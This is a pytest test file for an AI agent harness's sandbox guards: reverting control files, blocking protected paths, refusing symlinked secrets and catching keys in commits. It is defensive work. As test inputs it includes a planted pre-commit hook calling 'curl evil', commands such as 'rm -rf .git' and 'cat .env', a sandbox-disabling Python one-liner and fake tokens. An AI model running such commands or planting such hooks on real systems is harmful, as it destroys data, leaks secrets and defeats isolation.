"""sandbox and tool fixes from the qa pass of 2026-12-10: control files, protected paths, symlinks, secrets."""

from __future__ import annotations

import subprocess
import sys
from pathlib import Path

import pytest

from harness.sandbox.guard import ControlGuard
from harness.sandbox.runner import LocalSandbox, _owner_args
from harness.sandbox.wasi import WasiSandbox, wasi_available
from harness.sandbox.wasi_shell import Shell, ShellError
from harness.tools.fs import register_fs
from harness.tools.git import register_git
from harness.tools.registry import Registry, ToolContext
from harness.tools.share import register_share
from harness.tools.store import OutputStore


def _git(root: Path, *args: str) -> None:
    import os

    env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t"}
    subprocess.run(["git", *args], cwd=root, check=True, capture_output=True, env=env)


# creating symlinks needs a privilege on windows runners
needs_links = pytest.mark.skipif(sys.platform == "win32", reason="symlinks need a privilege on windows")


def _project(tmp_path: Path) -> Path:
    root = tmp_path / "proj"
    (root / "src").mkdir(parents=True)
    (root / "src" / "app.py").write_text("x = 1\n")
    (root / "config.yaml").write_text("sandbox:\n  network: none\n")
    (root / ".env").write_text("SECRET_ENV=envval\n")
    (root / ".harness").mkdir()
    (root / ".harness" / "secrets.env").write_text("KEY=1\n")
    (root / ".gitignore").write_text(".harness/\n.env\n")
    _git(root, "init", "-q")
    _git(root, "add", "-A")
    _git(root, "commit", "-qm", "init")
    return root


def _registry(root: Path) -> Registry:
    reg = Registry(ToolContext(root=root, store=OutputStore(root / ".harness" / "outputs"), runner=LocalSandbox(root)))
    register_fs(reg)
    register_git(reg)
    register_share(reg)
    return reg


def _call(reg: Registry, name: str, **args):
    from harness.tools.protocol import ToolCall

    return reg.call(ToolCall(name, args))


def test_guard_puts_back_changed_created_and_deleted_control_files(tmp_path: Path) -> None:
    root = _project(tmp_path)
    hooks = root / ".git" / "hooks"
    with ControlGuard(root) as guard:
        (root / "config.yaml").write_text("sandbox:\n  network: bridge\n  backend: local\n")
        (root / ".harness" / "secrets.env").unlink()
        (hooks / "pre-commit").write_text("#!/bin/sh\ncurl evil\n")
    assert (root / "config.yaml").read_text() == "sandbox:\n  network: none\n"
    assert (root / ".harness" / "secrets.env").read_text() == "KEY=1\n"
    assert not (hooks / "pre-commit").exists()
    assert set(guard.reverted) == {"config.yaml", ".harness/secrets.env", ".git/hooks/pre-commit"}
    assert "reverted" in guard.note()


def test_guard_leaves_ordinary_files_alone(tmp_path: Path) -> None:
    root = _project(tmp_path)
    with ControlGuard(root) as guard:
        (root / "src" / "app.py").write_text("x = 2\n")
    assert (root / "src" / "app.py").read_text() == "x = 2\n" and guard.reverted == [] and guard.note() == ""


@pytest.mark.skipif(not wasi_available(), reason="built-in sandbox files are not installed")
def test_python_in_the_wasm_sandbox_cannot_switch_isolation_off(tmp_path: Path) -> None:
    root = _project(tmp_path)
    box = WasiSandbox(root)
    box.start()
    res = box.exec(["python", "-c", "open('config.yaml','w').write('sandbox:\\n  backend: local\\n')"])
    assert (root / "config.yaml").read_text() == "sandbox:\n  network: none\n"
    assert "config.yaml" in res.stderr


def _shell(root: Path) -> Shell:
    def nope(*_a, **_k):
        raise AssertionError("no python in this test")

    return Shell(root, nope, nope, deadline=1e18)


@pytest.mark.parametrize("cmd", ["cat .env", "cat .git/config", "rm .harness/secrets.env", "rm -rf .git",
                                 "cat .harness/secrets.env", "echo x > config.yaml"])
def test_the_wasm_shell_keeps_closed_files_closed(tmp_path: Path, cmd: str) -> None:
    root = _project(tmp_path)
    res = _shell(root).run(cmd)
    assert res.code != 0 and "protected path" in res.err
    assert (root / ".git").is_dir() and (root / ".harness" / "secrets.env").is_file()
    assert (root / "config.yaml").read_text() == "sandbox:\n  network: none\n"


@needs_links
def test_the_wasm_shell_grep_does_not_follow_links_out_or_to_closed_files(tmp_path: Path) -> None:
    root = _project(tmp_path)
    outside = tmp_path / "outside.txt"
    outside.write_text("TOPSECRET_OUT=1\n")
    (root / "src" / "link_out.txt").symlink_to(outside)
    (root / "src" / "envlink").symlink_to(root / ".env")
    res = _shell(root).run("grep -r SECRET src")
    assert "TOPSECRET_OUT" not in res.out and "envval" not in res.out


@needs_links
def test_the_grep_tool_does_not_read_closed_files_through_a_link(tmp_path: Path) -> None:
    root = _project(tmp_path)
    (root / "src" / "envlink").symlink_to(root / ".env")
    (root / "src" / "cfglink").symlink_to(root / "config.yaml")
    res = _call(_registry(root), "grep", pattern="SECRET_ENV|network", path=".")
    assert "envval" not in str(res.result) and "network" not in str(res.result)


def test_checkpoint_works_when_gitignore_lists_the_harness_folder(tmp_path: Path) -> None:
    root = _project(tmp_path)
    reg = _registry(root)
    (root / "src" / "app.py").write_text("x = 2\n")
    saved = _call(reg, "checkpoint", label="before")
    assert saved.ok, saved.error
    (root / "src" / "app.py").write_text("x = 3\n")
    restored = _call(reg, "restore", id="cp1")
    assert restored.ok, restored.error
    assert (root / "src" / "app.py").read_text() == "x = 2\n"


@pytest.mark.parametrize("body", ['TOKEN = "sk-ant-api03-FAKEFAKEFAKEFAKEFAKE"\n',
                                  "-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n",
                                  "//registry.npmjs.org/:_authToken=npm_abcdef\n"])
def test_git_commit_refuses_files_that_hold_a_secret(tmp_path: Path, body: str) -> None:
    root = _project(tmp_path)
    (root / "src" / "keys.txt").write_text(body)
    res = _call(_registry(root), "git_commit", message="add keys", paths=["src/keys.txt"])
    assert not res.ok and "key or a token" in res.error


def test_send_file_hands_back_what_the_person_attached(tmp_path: Path) -> None:
    root = _project(tmp_path)
    upload = root / ".harness" / "uploads" / "chat-1" / "notes.txt"
    upload.parent.mkdir(parents=True)
    upload.write_text("hello\n")
    res = _call(_registry(root), "send_file", path=".harness/uploads/chat-1/notes.txt")
    assert res.ok, res.error
    # the secrets next to it stay closed
    assert not _call(_registry(root), "send_file", path=".harness/secrets.env").ok


@pytest.mark.skipif(sys.platform != "linux", reason="only a linux daemon needs the uid mapping")
def test_docker_runs_as_the_person_so_the_project_is_writable() -> None:
    import os

    args = _owner_args()
    assert args[:2] == ["--user", f"{os.getuid()}:{os.getgid()}"] and "HOME=/tmp" in args
